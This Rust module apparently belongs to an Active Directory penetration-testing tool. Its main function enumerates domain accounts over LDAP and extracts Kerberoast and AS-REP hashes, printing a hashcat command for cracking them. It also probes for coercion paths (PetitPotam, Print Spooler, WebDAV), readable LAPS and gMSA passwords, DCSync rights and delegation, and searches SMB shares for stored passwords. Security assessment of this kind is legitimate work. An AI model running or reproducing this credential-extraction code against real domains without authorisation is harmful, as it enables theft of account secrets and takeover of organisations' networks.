#![allow(dead_code)]

use crate::args::Args;
use crate::creds::Credential;
use crate::ldap::{attr_all, attr_first, LdapClient};
use crate::output::Output;
use anyhow::Result;

mod acl;
mod delegation;
mod endpoint;
mod gmsa;
mod gpo;
mod identity;
mod infrastructure;
mod network;
mod policy;
mod roasting;
pub mod types;

use acl::{check_acl_abuse, check_privileged_group_abuse};
pub use acl::{check_adminsdholder, check_dcsync_rights};
pub use delegation::check_delegation;
use endpoint::{check_laps, check_shadow_credentials};
pub use gmsa::check_gmsa;
use gpo::{check_gpo_abuse, check_gpp_xml_candidates, enum_gpos};
use identity::{check_sid_history, enum_protected_users};
use infrastructure::{check_exchange_ldap, enum_dns_records, enum_sites};
use network::{check_efs_coercion, check_print_spooler, check_webdav_hosts};
use policy::{check_machine_account_quota, enum_fgpps};
use roasting::{find_asrep_roastable, find_kerberoastable};
pub use types::*;

const UAC_ACCOUNTDISABLE: u32 = 0x0002;
const UAC_DONT_REQUIRE_PREAUTH: u32 = 0x400000;
const UAC_USE_DES_KEY_ONLY: u32 = 0x200000; // account forced to use DES encryption only

pub async fn run(args: &Args, cred: &Credential, domain: &str, out: &Output) -> Result<L3Result> {
    let dc = args.dc.as_deref().unwrap_or("");

    let mut ldap = crate::ldap::connect_with_args(dc, cred, domain, args)
        .await
        .map_err(|e| {
            out.err(&format!("LDAP bind failed: {}", e));
            e
        })?;

    let mut result = L3Result::default();

    result.kerberoastable_users = find_kerberoastable(&mut ldap, out).await?;

    // Native TGS-REQ Kerberoasting - request service tickets for all SPNs
    if !result.kerberoastable_users.is_empty() {
        let spns: Vec<(&str, &str)> = result
            .kerberoastable_users
            .iter()
            .filter(|a| a.enabled)
            .flat_map(|a| {
                a.spns
                    .iter()
                    .map(move |spn| (spn.as_str(), a.sam_account_name.as_str()))
            })
            .collect();

        if !spns.is_empty() {
            out.info(&format!(
                "Attempting TGS hash extraction for {} SPN(s)...",
                spns.len()
            ));

            let tgs_results = crate::kerberos::kerberoast(
                dc,
                args.kerberos_port,
                domain,
                &cred.username,
                cred.secret(),
                &spns,
            )
            .await;

            for r in tgs_results {
                match r {
                    Ok(h) => {
                        out.ok(&format!("[TGS HASH] {} -> {}", h.username, h.spn));
                        out.finding("  Hash:", &h.hash[..h.hash.len().min(80)]);
                        result.tgs_hashes.push(h.hash);
                    }
                    Err(e) => out.info(&format!("  TGS extract: {}", e)),
                }
            }
            if !result.tgs_hashes.is_empty() {
                out.ok(&format!(
                    "{} TGS hash(es) extracted - crack with: hashcat -m 13100",
                    result.tgs_hashes.len()
                ));
            }
        }
    }

    result.asrep_roastable_users = find_asrep_roastable(&mut ldap, out).await?;
    result.gpos = enum_gpos(&mut ldap, out).await?;
    result.machine_account_quota = check_machine_account_quota(&mut ldap, out).await;
    result.fgpps = enum_fgpps(&mut ldap, out).await?;
    result.dns_records = enum_dns_records(&mut ldap, domain, out).await;

    // AS-REP hash extraction - only attempt if we have AS-REP roastable accounts
    if !result.asrep_roastable_users.is_empty() {
        let usernames: Vec<&str> = result
            .asrep_roastable_users
            .iter()
            .filter(|a| a.enabled)
            .map(|a| a.sam_account_name.as_str())
            .collect();
        if !usernames.is_empty() {
            out.info(&format!(
                "Attempting AS-REP hash extraction for {} account(s)...",
                usernames.len()
            ));
            let hashes =
                crate::kerberos::asrep_roast(dc, args.kerberos_port, domain, &usernames).await;
            for r in &hashes {
                match r {
                    Ok(h) => {
                        out.ok(&format!("[AS-REP HASH] {}", h.username));
                        out.finding("  Hash:", &h.hash);
                        result.asrep_hashes.push(h.hash.clone());
                    }
                    Err(e) => out.info(&format!("  AS-REP {}: {}", usernames[0], e)),
                }
            }
        }
    }

    // Check dangerous group memberships (Account Operators, Backup Operators, Print Operators, Server Operators)
    // Members of these groups can escalate to Domain Admin via various techniques.
    result.dangerous_rights = check_privileged_group_abuse(&mut ldap, out).await;

    // ACL scan: look for non-admin write rights on high-value objects
    let (acl_findings, acl_complete) = check_acl_abuse(&mut ldap, domain, out).await;
    result.acl_findings = acl_findings;
    result.record(
        "acl-scan",
        if acl_complete {
            CheckResult::Complete
        } else {
            CheckResult::Partial
        },
        if acl_complete {
            ""
        } else {
            "one or more LDAP searches failed"
        },
    );

    // Sites & Subnets enumeration
    result.sites = enum_sites(&mut ldap, out).await;

    // Exchange Server detection via LDAP Configuration NC
    check_exchange_ldap(&mut ldap, out).await;

    // GPO abuse detection: GPOs linked to Domain Controllers OU or domain root with "Restricted Groups" / Scheduled Tasks
    check_gpo_abuse(&mut ldap, domain, out).await;

    // GPP cpassword (MS14-025): check SYSVOL for GPP XML files containing static-key-encrypted passwords
    let gpp_status = check_gpp_xml_candidates(dc, domain, cred, out).await;
    result.record(
        "gpp-cpassword",
        gpp_status,
        "SYSVOL listing and XML content",
    );

    // SID History: accounts with sIDHistory set may carry privileges from another domain
    result.sid_history = check_sid_history(&mut ldap, out).await;

    // Protected Users group: accounts NOT in this group are exposed to NTLM/RC4/delegation attacks
    result.protected_users = enum_protected_users(&mut ldap, out).await;

    // EFS RPC probe: PetitPotam (MS-EFSR) coercion via EFS encrypted file operations
    result.efs_coerce_possible = check_efs_coercion(dc, out).await;

    // Print Spooler RPC probe: if Spooler is running on DC, coercion attacks are possible
    result.spooler_exposed = check_print_spooler(dc, out).await;

    // WebDAV/WebClient detection: hosts with WebClient service enable relay via webdav:// UNC
    result.webdav_hosts = check_webdav_hosts(dc, out).await;

    // LAPS deployment and readability check
    let (laps_deployed, laps_readable) = check_laps(&mut ldap, out).await;
    result.laps_deployed = laps_deployed;
    result.laps_readable = laps_readable;

    // Shadow credentials: msDS-KeyCredentialLink set on non-DC accounts
    result.shadow_cred_accounts = check_shadow_credentials(&mut ldap, out).await;

    // DCSync rights: check for non-admin trustees with replication rights on domain NC
    result.dcsync_rights = check_dcsync_rights(&mut ldap, domain, out).await;

    // Kerberos delegation: unconstrained and constrained delegation detection
    let (unc, con) = check_delegation(&mut ldap, out).await;
    result.unconstrained_deleg = unc;
    result.constrained_deleg = con;

    // AdminSDHolder backdoor: unexpected ACEs on the AdminSDHolder object
    result.adminsdholder_backdoors = check_adminsdholder(&mut ldap, domain, out).await;

    // GMSA: Group Managed Service Accounts - readable msDS-ManagedPassword = instant NT hash
    let (gmsa_accounts, gmsa_readable) = check_gmsa(&mut ldap, out).await;
    result.gmsa_accounts = gmsa_accounts;
    result.gmsa_readable = gmsa_readable;

    // SMB credential hunting: scan accessible shares for files likely to contain passwords
    // This is the #1 real-world pentest path per CrowdStrike 2024 research
    result.cred_hunt_hits =
        crate::smb::cred_hunt::hunt_shares(dc, domain, &cred.username, &cred.password, out).await;

    if !ldap.query_errors.is_empty() {
        result.record(
            "ldap-queries",
            CheckResult::Partial,
            format!(
                "{} LDAP query error(s); some empty results may be incomplete: {}",
                ldap.query_errors.len(),
                ldap.query_errors.join("; ")
            ),
        );
    } else {
        result.ok("ldap-queries");
    }

    // Record overall L3 completion status
    if result
        .check_status
        .iter()
        .all(|s| s.status == CheckResult::Complete)
    {
        result.ok("l3-complete");
    } else {
        result.record(
            "l3-complete",
            CheckResult::Partial,
            "one or more checks incomplete",
        );
    }

    // Print failed checks summary if any
    let failed: Vec<_> = result
        .check_status
        .iter()
        .filter(|s| s.status == CheckResult::Failed)
        .collect();
    if !failed.is_empty() {
        out.warn(&format!(
            "[!] {} check(s) failed (results may be incomplete):",
            failed.len()
        ));
        for s in &failed {
            out.warn(&format!("    {} - {}", s.check, s.note));
        }
    }

    ldap.unbind().await;
    Ok(result)
}

/// Lightweight L3 run for additional credentials (multi-cred dedup).
/// Runs only Kerberoast TGS extraction and ACL checks - skips everything already
/// collected from the primary credential (user enum, AS-REP, GPOs, CVE, etc.).
pub async fn run_kerberoast_only(
    args: &Args,
    cred: &Credential,
    domain: &str,
    dc: &str,
    ldap: &mut LdapClient,
    out: &Output,
) -> L3Result {
    let mut result = L3Result::default();

    // Kerberoast TGS - different accounts may successfully request different SPNs
    // (e.g., if SPN is restricted by ACL or the original credential was low-priv)
    match find_kerberoastable(ldap, out).await {
        Ok(spn_accounts) => {
            let spns: Vec<(&str, &str)> = spn_accounts
                .iter()
                .filter(|a| a.enabled)
                .flat_map(|a| {
                    a.spns
                        .iter()
                        .map(move |spn| (spn.as_str(), a.sam_account_name.as_str()))
                })
                .collect();
            if !spns.is_empty() {
                let tgs_results = crate::kerberos::kerberoast(
                    dc,
                    args.kerberos_port,
                    domain,
                    &cred.username,
                    cred.secret(),
                    &spns,
                )
                .await;
                for h in tgs_results.into_iter().flatten() {
                    result.tgs_hashes.push(h.hash);
                }
            }
            result.kerberoastable_users = spn_accounts;
        }
        Err(e) => out.warn(&format!(
            "[{}] Kerberoast enum failed: {}",
            cred.username, e
        )),
    }

    // ACL checks - a different user may have different rights visible
    let (acl_findings, acl_complete) = check_acl_abuse(ldap, domain, out).await;
    result.acl_findings = acl_findings;
    result.record(
        "acl-scan",
        if acl_complete {
            CheckResult::Complete
        } else {
            CheckResult::Partial
        },
        if acl_complete {
            ""
        } else {
            "one or more LDAP searches failed"
        },
    );

    result
}
